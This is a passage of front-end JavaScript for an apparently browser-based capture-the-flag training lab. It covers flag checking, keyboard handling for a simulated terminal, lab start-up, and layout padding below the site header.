      var inp = document.getElementById("bs-flag-in").value.trim(), msg = document.getElementById("bs-flag-msg");
      if (!currentLab.flag) return; if (currentLab.tasks.length && !isLabAllDone(currentLab)) { msg.textContent = "Complete all " + currentLab.tasks.length + " tasks first to unlock the flag."; msg.className = "bs-flag-msg err"; return; }
      if (inp === currentLab.flag) {
        if (!state.flags) state.flags = {};
        state.flags[currentLab.id] = true;
        saveState(state);
        msg.textContent = "FLAG VERIFIED! Room complete."; msg.className = "bs-flag-msg ok";
        printLine("&#10003; FLAG ACCEPTED for " + escHtml(currentLab.title) + "!", "bs-tl-ok");
      } else {
        msg.textContent = "Not quite — double-check the output in the terminal."; msg.className = "bs-flag-msg err";
      }
    });
    rootEl.addEventListener("click", function (e) {
      var qc = e.target.closest("[data-qcmd]");
      if (qc) { executeLine(qc.getAttribute("data-qcmd")); termIn.focus(); }
    });
    termShell.addEventListener("click", function (e) { if (!e.target.closest("button") && !window.getSelection().toString()) termIn.focus(); });
    termIn.addEventListener("keydown", function (e) {
      if (e.key === "Enter") { e.preventDefault(); var v = termIn.value; termIn.value = ""; executeLine(v); }
      else if (e.key === "ArrowUp") { e.preventDefault(); if (history.length && histIdx > 0) termIn.value = history[--histIdx]; }
      else if (e.key === "ArrowDown") { e.preventDefault(); if (histIdx < history.length - 1) termIn.value = history[++histIdx]; else { histIdx = history.length; termIn.value = ""; } }
      else if (e.key === "Tab") { e.preventDefault(); tabComplete(); }
      else if (e.ctrlKey && e.key.toLowerCase() === "l") { e.preventDefault(); clearTerm(); }
      else if (e.ctrlKey && e.key.toLowerCase() === "c") { e.preventDefault(); printLine('<span class="bs-tl-prompt">' + escHtml(user + "@" + hostName) + '</span>:<span class="bs-tl-path">' + escHtml(displayPath()) + '</span>' + (user === "root" ? "#" : "$") + " " + escHtml(termIn.value) + "^C"); termIn.value = ""; }
    });

    try { openLab(currentLab, false); updatePrompt(); if (termIn) termIn.focus(); } catch (err) { console.error("LAB INIT ERROR:", err); }
  }

  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", init);
  else init();
})();
/* Dynamic clearance below fixed/absolute #siteHeader so navbar never clips labs */
(function () {
  function syncLabsNavGap() {
    var hdr = document.getElementById("siteHeader") || document.querySelector("header.topbar");
    var wrap = document.getElementById("bs-labs-root");
    if (!hdr || !wrap) return;
    var pos = window.getComputedStyle(hdr).position;
    if (pos === "fixed" || pos === "absolute") {
      var navBottom = Math.ceil(hdr.getBoundingClientRect().bottom);
      var bodyPad = parseFloat(window.getComputedStyle(document.body).paddingTop) || 0;
      var gap = Math.max(14, navBottom - bodyPad + 14);
      wrap.style.setProperty("padding-top", gap + "px", "important");
      wrap.style.setProperty("margin-top", "0px", "important");
    } else {
      wrap.style.setProperty("padding-top", "14px", "important");
      wrap.style.setProperty("margin-top", "0px", "important");
    }
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", syncLabsNavGap);
  else syncLabsNavGap();
  window.addEventListener("load", syncLabsNavGap);
  window.addEventListener("resize", syncLabsNavGap);
  setTimeout(syncLabsNavGap, 150);
})();